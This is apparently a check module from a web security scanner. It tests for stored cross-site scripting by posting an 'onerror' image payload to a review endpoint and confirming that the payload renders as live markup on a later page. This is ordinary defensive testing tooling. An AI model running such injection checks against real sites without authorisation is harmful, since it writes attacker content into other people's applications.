'use strict';

/**
 * Stored XSS on the write-then-read path.
 *
 * A reflected probe only proves the echo. The stored class needs the payload to
 * be written, then read back by a different request - a product review, a
 * profile field, a comment - and to land in a context a browser parses as
 * markup. `util.liveReflection` answers that last part: it rejects the echo
 * inside a textarea, a comment, a JSON string or an escaped attribute, which is
 * where most "stored XSS" reports die on re-test.
 *
 * Intrusive: it writes content.
 */

const util = require('../util');

module.exports = {
  id: 'stored-xss-review',
  name: 'Stored XSS on the write-then-read path',
  category: 'Injection',
  severity: 'High',
  description: 'Writes an XSS marker through a POST endpoint, reads the page that renders it back and reports only when the marker appears in a position a browser parses as markup. The inert-context check rejects echoes inside textareas, comments, JSON and escaped attributes.',
  tags: ['xss', 'stored', 'injection', 'review'],
  intrusive: true,
  params: [
    { name: 'postPath', label: 'Write endpoint', default: '/api/Products/1/reviews', help: 'The POST that stores the content' },
    { name: 'readPath', label: 'Read endpoint', default: '/', help: 'The page that renders it' },
    { name: 'field', label: 'Body field', default: 'message' },
    { name: 'payload', label: 'Payload', default: '<img src=x onerror=alert(1)>' },
  ],
  async run(ctx) {
    const postPath = String(ctx.params.postPath || '/api/Products/1/reviews');
    const readPath = String(ctx.params.readPath || '/');
    const field = String(ctx.params.field || 'message');
    const marker = ctx.marker('nxstored');
    const payload = String(ctx.params.payload || '<img src=x onerror=alert(1)>').replace('nxstored', marker);

    const write = await ctx.http(postPath, {
      method: 'POST',
      body: { [field]: payload, rating: 5, author: `nexus-${marker}` },
      headers: { 'Content-Type': 'application/json' },
    });
    ctx.log(`POST ${postPath} → ${write.ok ? write.status : write.error} · ${String(write.body || '').length} B`);
    if (!write.ok || write.status >= 400) {
      ctx.log('the write did not succeed; the stored path cannot be tested from this session');
      return;
    }

    const read = await ctx.http(readPath);
    if (!read.ok) { ctx.log(`read failed: ${read.error}`); return; }
    const body = String(read.body || '');
    const at = body.indexOf(payload);
    ctx.log(
      at < 0
        ? `marker payload not found on ${readPath} (${body.length} B read)`
        : `marker payload found at byte ${at} on ${readPath}`,
    );

    if (at < 0) {
      const escaped = body.includes(payload.replace(/</g, '&lt;'));
      ctx.log(escaped ? 'the content is rendered but entity-encoded, which is inert' : 'the content did not reach the read page');
      return;
    }

    const inert = util.inertContext(body, at, payload);
    if (inert) {
      ctx.log(`reflection is inert: ${inert}`);
      return;
    }

    ctx.finding({
      severity: 'High',
      title: 'Stored XSS: written content is rendered as live markup',
      endpoint: read.url,
      payload,
      confidence: 'confirmed',
      evidence: {
        writePath: postPath,
        readPath,
        field,
        marker,
        offset: at,
        context: util.snippet(body, payload, 180),
      },
      note: 'The payload survived into a parseable context on a different request. Re-open the page in a browser to see the handler fire.',
    });
  },
};
